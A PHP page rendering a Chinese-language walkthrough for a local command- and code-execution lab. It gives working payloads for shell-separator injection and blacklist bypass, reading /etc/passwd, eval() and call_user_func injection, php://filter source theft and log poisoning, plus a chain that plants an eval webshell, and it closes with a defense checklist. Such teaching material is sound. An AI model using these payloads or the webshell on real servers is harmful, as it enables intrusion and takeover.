<?php
/**
 * Writeup · 通关手册（站内页面）
 * 所有回显均为本机 PHP 8.2.9 / Windows 环境下的真实执行结果
 */

declare(strict_types=1);

require __DIR__ . '/config.php';

/**
 * 注意：命令分隔符与系统强相关，页面里的 payload 按当前系统给出。
 * Windows: & && |
 * Linux  : ; && | $() `` 以及换行
 */
$win = LAB_WIN;

$p = [
    'l1_normal'  => '127.0.0.1',
    'l1_payload' => $win ? '127.0.0.1 & whoami' : '127.0.0.1; whoami',
    'l1_alt'     => $win ? '127.0.0.1 && dir C:\\' : '127.0.0.1 | id',
    'l2_blocked' => '127.0.0.1; whoami',
    'l2_payload' => '127.0.0.1 & whoami',
    'l2_nl'      => '127.0.0.1%0awhoami',
    'l2_sub'     => '$(whoami).example.com',
    'l3_base'    => '127.0.0.1',
    'l3_time'    => $win ? '127.0.0.1 & ping -n 6 127.0.0.1' : '127.0.0.1 & sleep 5',
    'l3_write'   => '127.0.0.1 & echo pwned > ' . LAB_ROOT . DIRECTORY_SEPARATOR . 'logs' . DIRECTORY_SEPARATOR . 'poc.txt',
    'c1_payload' => "1;system('whoami')",
    'c1_phpinfo' => '1;phpinfo()',
    'c1_bad'     => '1+',
    'c2_fn'      => 'fn=system&arg=whoami',
    'c3_normal'  => 'pages/help.php',
    'c3_filter'  => 'php://filter/convert.base64-encode/resource=../config.php',
    'c3_log'     => '../logs/attack.log',
    'chain_cmd'  => '127.0.0.1 & echo ^<?php @eval($_POST[1]);?^> > ' . LAB_ROOT . DIRECTORY_SEPARATOR . 'shell.php',
    'chain_post' => "1=system('whoami');",
];
?>
<?php lab_header('Writeup · 命令执行 / 代码执行', '6 个关卡的完整解法：每一步输入什么、为什么成立、回显长什么样、怎么修'); ?>

<section class="card">
  <h2>目录</h2>
  <div class="toc">
    <a href="#setup">0 · 环境自检</a>
    <a href="#cmd-l1">命令执行 L1</a>
    <a href="#cmd-l2">命令执行 L2</a>
    <a href="#cmd-l3">命令执行 L3</a>
    <a href="#code-l1">代码执行 L1</a>
    <a href="#code-l2">代码执行 L2</a>
    <a href="#code-l3">代码执行 L3</a>
    <a href="#chain">完整利用链</a>
    <a href="#defense">防御清单</a>
    <a href="/wp.php">← 总览</a>
  </div>
  <p class="meta">
    本文所有回显都是在本机 <code>PHP <?= h(PHP_VERSION) ?></code> / <code><?= h(PHP_OS_FAMILY) ?></code> 上真实跑出来的；
    payload 里的命令分隔符按当前系统生成（Windows 用 <code>&amp;</code>，Linux 用 <code>;</code>）。
  </p>
</section>

<!-- ================= 0 · 环境自检 ================= -->
<section class="card" id="setup">
  <h2>0 · 环境自检（先确认能不能打通）</h2>
  <ol class="steps">
    <li>打开 <a href="/">首页</a>，看「运行环境」卡片：<code>system()</code> / <code>exec()</code> / <code>shell_exec()</code> 必须都是「可用」。</li>
    <li>如果显示「被禁用」：小皮面板 → PHP 设置 → <code>disable_functions</code> 里删掉这三个函数 → 重启 PHP。</li>
    <li>确认站点根目录就是 <code><?= h(LAB_ROOT) ?></code>，否则静态资源与关卡链接会 404。</li>
  </ol>
  <p class="meta">命令执行关卡依赖 shell，代码执行关卡只依赖 PHP 本身 —— 就算 <code>disable_functions</code> 禁用了全部命令函数，代码执行与文件包含依旧可以打通。</p>
</section>

<!-- ================= 命令执行 L1 ================= -->
<section class="card" id="cmd-l1">
  <h2>命令执行 L1 · 无过滤拼接（system）</h2>
  <p class="sub">目标：让「Ping 检测」这个功能多执行一条你自己的命令。</p>

  <ol class="steps">
    <li>先正常访问 <a href="/rce/cmd-level1.php?ip=<?= h(urlencode($p['l1_normal'])) ?>"><code>?ip=<?= h($p['l1_normal']) ?></code></a>，确认功能可用，回显是 4 行 ping 结果。</li>
    <li>把输入换成 <code><?= h($p['l1_payload']) ?></code> 再提交。</li>
    <li>回显末尾多出一行用户名 —— 命令拼接成功。</li>
  </ol>

  <h3>真实回显（截取）</h3>
<pre class="out">正在 Ping 127.0.0.1 具有 32 字节的数据:
来自 127.0.0.1 的回复: 字节=32 时间&lt;1ms TTL=64
来自 127.0.0.1 的回复: 字节=32 时间&lt;1ms TTL=64

127.0.0.1 的 Ping 统计信息:
    数据包: 已发送 = 2，已接收 = 2，丢失 = 0 (0% 丢失)，
DELL                    &lt;-- 这一行是 whoami 的输出</pre>
  <p class="meta">页面底部会打印「实际执行的命令」，可以直接看到注入后的完整命令行长什么样。</p>

  <h3>为什么成立</h3>
<pre class="code">$cmd = '<?= h(ping_prefix()) ?>' . $ip;   // $ip = "127.0.0.1 &amp; whoami"
system($cmd . ' 2>&amp;1');
// shell 收到：<?= h(ping_prefix()) ?>127.0.0.1 &amp; whoami</pre>
  <p class="sub" style="margin-bottom:0">
    shell 把 <code>&amp;</code> 当作「命令分隔符」，于是「一个参数」变成了「两条命令」。
    常用的分隔符：<code>;</code> <code>&amp;</code> <code>&amp;&amp;</code> <code>|</code> <code>||</code> 换行。
    换成 <code><?= h($p['l1_alt']) ?></code> 可以执行任意命令，例如列目录、看网络配置、建账号。
  </p>
</section>

<!-- ================= 命令执行 L2 ================= -->
<section class="card" id="cmd-l2">
  <h2>命令执行 L2 · 黑名单绕过</h2>
  <p class="sub">目标：这关过滤了 <code>;</code> <code>&amp;&amp;</code> <code>|</code> <code>`</code> 四种写法，绕过去。</p>

  <ol class="steps">
    <li>先按 L1 的思路提交 <code><?= h($p['l2_blocked']) ?></code> —— 分号被 <code>str_replace</code> 删掉，变成 <code>nslookup 127.0.0.1 whoami</code>，只是把 whoami 当成了第二个域名参数，不会执行。</li>
    <li>改用单个 <code>&amp;</code>：<code><?= h($p['l2_payload']) ?></code>。因为黑名单只删了 <code>&amp;&amp;</code>，单个 <code>&amp;</code> 原样保留。</li>
    <li>回显末尾出现用户名，绕过成功。</li>
  </ol>

  <h3>真实回显（截取）</h3>
<pre class="out">DNS request timed out.
    timeout was 2 seconds.
服务器:  UnKnown
Address:  10.3.9.1

名称:    localhost
Address:  127.0.0.1

DELL                    &lt;-- 注入的命令被执行了</pre>
  <p class="meta">离线环境里 <code>nslookup</code> 会超时，不影响注入 —— 看最后那行 whoami 输出即可。</p>

  <h3>其他绕过思路</h3>
  <table class="tbl">
    <tr><th style="width:150px">写法</th><th>payload</th><th>适用</th></tr>
    <tr><td>单个 &amp;</td><td><code><?= h($p['l2_payload']) ?></code></td><td>Windows / Linux 都可用（Windows 最稳）</td></tr>
    <tr><td>换行</td><td><code><?= h($p['l2_nl']) ?></code></td><td>Linux 可靠；Windows 的 cmd.exe 对裸 <code>\n</code> 不作为分隔符（本机实测无效）</td></tr>
    <tr><td>命令替换</td><td><code><?= h($p['l2_sub']) ?></code></td><td>仅 Linux/macOS：<code>$()</code> 里的内容先执行</td></tr>
    <tr><td>空格替代</td><td><code>example.com &amp; cat$IFS/etc/passwd</code></td><td>仅 Linux：<code>$IFS</code> 当空格用</td></tr>
  </table>

  <h3>为什么黑名单一定失败</h3>
  <p class="sub" style="margin-bottom:0">
    shell 的分隔符与展开语法是一个<strong>开放集合</strong>，而黑名单只列举了已知的几种。
    漏掉一个 <code>&amp;</code>，整条防线就等于没有。正确方向是白名单 + 转义，见 <a href="/fix/cmd-ping.php">修复对照</a>。
  </p>
</section>

<!-- ================= 命令执行 L3 ================= -->
<section class="card" id="cmd-l3">
  <h2>命令执行 L3 · 无回显盲执行</h2>
  <p class="sub">目标：页面什么都不返回，只有一句「任务已提交」，证明命令真的执行了。</p>

  <h3>方法一：时间差</h3>
  <ol class="steps">
    <li>基线：提交 <code><?= h($p['l3_base']) ?></code>，记录页面耗时（本机约 <strong>1341 ms</strong>）。</li>
    <li>提交 <code><?= h($p['l3_time']) ?></code>，本机耗时变成 <strong>6559 ms</strong>。</li>
    <li>多出来的 5 秒就是你注入的 <code>ping -n 6</code> —— 命令确实被执行了。</li>
  </ol>
<pre class="out">✔ 任务已提交，耗时 1341 ms（服务端实际执行的命令：<?= h(ping_prefix()) ?>127.0.0.1）
✔ 任务已提交，耗时 6559 ms（服务端实际执行的命令：<?= h(ping_prefix()) ?>127.0.0.1 &amp; ping -n 6 127.0.0.1）</pre>

  <h3>方法二：写文件带外</h3>
  <ol class="steps">
    <li>提交 <code><?= h($p['l3_write']) ?></code>。</li>
    <li>访问 <a href="/logs/poc.txt">/logs/poc.txt</a>，看到 <code>pwned</code>。</li>
  </ol>
  <p class="meta">能写文件就能写 webshell，这一步直接接下面「完整利用链」。</p>

  <h3>为什么成立</h3>
<pre class="code">exec($cmd . ' 2>&amp;1', $ignored);   // 结果被丢弃，但命令真的跑了
echo '任务已提交';</pre>
  <p class="sub" style="margin-bottom:0">
    「没有回显」只影响<strong>读取</strong>结果的方式，不影响<strong>执行</strong>本身。
    真实场景里这类盲执行同样可以：写文件落 webshell、反弹 shell、内网端口探测、DNS 带外。
  </p>
</section>

<!-- ================= 代码执行 L1 ================= -->
<section class="card" id="code-l1">
  <h2>代码执行 L1 · eval()</h2>
  <p class="sub">目标：这个「计算器」会把输入拼进 <code>eval('echo ' . $code . ';')</code>，让它在算数之外再干活。</p>

  <ol class="steps">
    <li>正常输入 <code>1+1</code>，得到 <code>2</code>。</li>
    <li>输入 <code><?= h($p['c1_payload']) ?></code>：先用 <code>;</code> 结束 echo 语句，再写自己的代码。</li>
    <li>回显是 <code>1DELL</code> —— 前面的 1 是 echo 的输出，后面的 DELL 来自 whoami。</li>
  </ol>

  <h3>真实回显</h3>
<pre class="out">1DELL

实际执行的代码：echo 1;system('whoami');</pre>

  <h3>常用 payload</h3>
  <table class="tbl">
    <tr><th style="width:110px">目的</th><th>payload</th></tr>
    <tr><td>探针</td><td><code><?= h($p['c1_phpinfo']) ?></code>（回显会被转义成文本展示，够证明执行）</td></tr>
    <tr><td>命令执行</td><td><code><?= h($p['c1_payload']) ?></code></td></tr>
    <tr><td>读文件</td><td><code>1;echo file_get_contents('C:/Windows/win.ini')</code></td></tr>
    <tr><td>列目录</td><td><code>1;print_r(scandir('.'))</code></td></tr>
  </table>
  <p class="meta">
    失败样例：提交 <code><?= h($p['c1_bad']) ?></code> 会得到 <code>ParseError: syntax error, unexpected token ";"</code>，
    说明 payload 语法错误时 eval 直接抛异常，不算执行成功 —— 排错时先看这一条。
  </p>

  <h3>为什么成立</h3>
  <p class="sub" style="margin-bottom:0">
    <code>eval()</code> 是语言构造，不是函数，<code>disable_functions</code> 禁不掉它；
    它把字符串当代码编译执行，所以「输入数据」直接变成了「代码」。修复见 <a href="/fix/code-eval.php">修复对照</a>。
  </p>
</section>

<!-- ================= 代码执行 L2 ================= -->
<section class="card" id="code-l2">
  <h2>代码执行 L2 · 动态回调（call_user_func）</h2>
  <p class="sub">目标：函数名和参数都从 URL 来，把函数名换成能执行命令的函数。</p>

  <ol class="steps">
    <li>正常用法：<a href="/rce/code-level2.php?fn=strtoupper&amp;arg=hello"><code>?fn=strtoupper&amp;arg=hello</code></a> → <code>HELLO</code>。</li>
    <li>把 fn 换成 <code>system</code>，arg 换成 <code>whoami</code>：<code>?<?= h($p['c2_fn']) ?></code>。</li>
    <li>回显 <code>DELL</code>，代码执行 → 命令执行。</li>
  </ol>

  <h3>真实回显</h3>
<pre class="out">DELL

实际调用：system('whoami')</pre>

  <h3>同类写法</h3>
  <p class="sub" style="margin-bottom:0">
    <code>call_user_func($fn, $arg)</code>、<code>call_user_func_array($fn, $args)</code>、
    变量函数 <code>$fn($arg)</code>、<code>array_map($fn, $arr)</code>、<code>usort($arr, $fn)</code>、
    以及 Laravel 里常见的 <code>Resolver</code> 动态解析 —— 都属于「调用目标可控」，审计时很容易漏。
  </p>
  <p class="meta">
    版本差异：PHP 8 已移除 <code>assert()</code> 的字符串执行能力和 <code>create_function()</code>，
    网上很多老 payload（<code>fn=assert&amp;arg=phpinfo()</code>）在 PHP 8 下会直接失效，改用 <code>system</code> / <code>shell_exec</code> / <code>file_get_contents</code>。
  </p>

  <h3>为什么成立</h3>
  <p class="sub" style="margin-bottom:0">
    代码里看不到 <code>eval</code>，危险来自「间接调用」这一层。防御方式不是检查参数，而是把可调用函数收敛成白名单。
  </p>
</section>

<!-- ================= 代码执行 L3 ================= -->
<section class="card" id="code-l3">
  <h2>代码执行 L3 · include 文件包含</h2>
  <p class="sub">目标：<code>?page=</code> 直接进 <code>include</code>，先读源码，再想办法执行代码。</p>

  <h3>① 正常功能</h3>
  <p class="sub" style="margin-bottom:0">
    <a href="/rce/code-level3.php?page=pages/help.php"><code>?page=pages/help.php</code></a> —— 相对路径的基准是脚本的工作目录
    <code><?= h(str_replace('\\', '/', getcwd() ?: '')) ?></code>，页面底部会提示。
  </p>

  <h3>② 路径穿越：读任意文件</h3>
  <ol class="steps">
    <li>提交 <code>?page=<?= h($p['c3_log']) ?></code>，能读到日志文件，看到自己前面几关的 payload。</li>
    <li>把路径再往上跳 <code>../../config.php</code> 会跑到 <code>D:\codeing</code>（因为基准是 <code>rce/</code>，只上一级才是靶场根目录）。</li>
  </ol>

  <h3>③ php://filter：读 PHP 源码</h3>
  <p class="sub">直接包含 <code>config.php</code> 会被 PHP 执行、什么都不输出；用 filter 先 base64 编码，就能把源码原样读出来：</p>
<pre class="code">?page=<?= h($p['c3_filter']) ?></pre>
<pre class="out">PD9waHAKLyoqCiAqIFBIUCDmvI/mtJ7pnbblnLogwrcg5YWs5YWx6YWN572u5LiO6aG16Z2i5qGG5p62CiAqCiAqIOWuieWFqOWjsOaYju+8muacrOmhueebruaVheaEj+S/neeVmeWRveS7pOaJp+ihjCAvIOS7o+eggeaJp+ihjOa8j+a0nu+8jOS7heS+m+acrOWcsOmalOemu+eOr+Wig+aVmeWtpua8lOekuuOAggo...</pre>
  <p class="meta">把输出 base64 解码即得源码：开头的 <code>PD9waHAK</code> 解码后就是 <code>&lt;?php</code>。这也是审计时判断「是不是 PHP 源码」的快捷特征。</p>

  <h3>④ 包含日志 → 执行代码</h3>
  <p class="sub" style="margin-bottom:0">
    日志里记录的是原始 payload。<strong>只要让某条 payload 带上 <code>&lt;?php</code>，这份日志就成了可执行的 PHP 文件</strong>，
    再通过文件包含加载它即可。这是真实渗透里非常经典的「LFI + 日志投毒 → RCE」链。
  </p>
</section>

<!-- ================= 完整利用链 ================= -->
<section class="card" id="chain">
  <h2>完整利用链 · 从无回显到 webshell</h2>
  <p class="sub">把 L3（盲命令执行）和代码执行串起来，就是从「什么回显都没有」到「持久化控制」的完整过程。</p>

  <ol class="steps">
    <li>用命令执行 L3 写一句话木马到站点目录：
<pre class="code"><?= h($p['chain_cmd']) ?></pre>
      <span class="meta">Windows 的 <code>cmd.exe</code> 需要把 <code>&lt;</code> <code>&gt;</code> 用 <code>^</code> 转义，否则会被当作重定向符。</span>
    </li>
    <li>确认文件落地：站点根目录出现 <code>shell.php</code>，内容是 <code>&lt;?php @eval($_POST[1]);?&gt;</code>。</li>
    <li>访问 <code>/shell.php</code>，POST <code><?= h($p['chain_post']) ?></code>，返回 <strong>DELL</strong> —— 拿下权限。</li>
    <li>此后用蚁剑 / 冰蝎连接同一地址即可图形化操作（本靶场不建议，命令行足够说明问题）。</li>
  </ol>

  <p class="err" style="margin-top:16px">
    注意：<code>@eval($_POST[1])</code> 里的代码<strong>必须带分号</strong>。本机实测传 <code>system('whoami')</code>（不写分号）会报
    <code>Parse error: syntax error, unexpected end of file</code>，写成 <code>system('whoami');</code> 才返回 DELL。
  </p>

  <h3>实验后务必清理</h3>
<pre class="code">del /q <?= h(LAB_ROOT) ?>\shell.php
del /q <?= h(LAB_ROOT) ?>\logs\poc.txt
rem 日志里可能残留 &lt;?php 片段，浏览器访问 /logs.php?clear=1 清空</pre>
</section>

<!-- ================= 防御清单 ================= -->
<section class="card" id="defense">
  <h2>防御清单</h2>
  <table class="tbl">
    <tr><th style="width:150px">漏洞类型</th><th>正确做法</th><th>典型错误</th></tr>
    <tr>
      <td>命令执行</td>
      <td>优先不用 shell（<code>fsockopen</code> / <code>curl</code>）；必须用则 <code>escapeshellarg()</code> + 输入白名单；<code>disable_functions</code> 关掉危险函数</td>
      <td>手拼引号、黑名单删符号、只在前端校验</td>
    </tr>
    <tr>
      <td>eval / 动态回调</td>
      <td>彻底不用 <code>eval</code>，改用结构化解析；动态调用的函数名走白名单映射</td>
      <td>用黑名单禁 <code>system</code>、依赖 <code>assert</code> 已废弃</td>
    </tr>
    <tr>
      <td>文件包含</td>
      <td>入参映射成白名单键，路径由服务端决定；<code>realpath</code> 校验边界；<code>allow_url_include=Off</code>、<code>open_basedir</code></td>
      <td>直接拼 <code>$_GET</code> 进 include、只过滤 <code>../</code></td>
    </tr>
    <tr>
      <td>纵深防御</td>
      <td>Web 进程低权限运行；上传/日志目录禁止解析 PHP；把日志目录移出站点根目录</td>
      <td>以管理员/root 跑 Web；<code>logs/</code> 可被 Web 访问且可被包含</td>
    </tr>
  </table>
  <p class="meta">每一行都能在 <a href="/fix/">修复对照</a> 里看到对应的安全代码，建议对着两版 diff 讲一遍。</p>
</section>

<p class="meta"><a href="/">← 返回首页</a> · <a href="/logs.php">查看执行日志</a></p>

<?php lab_footer(); ?>
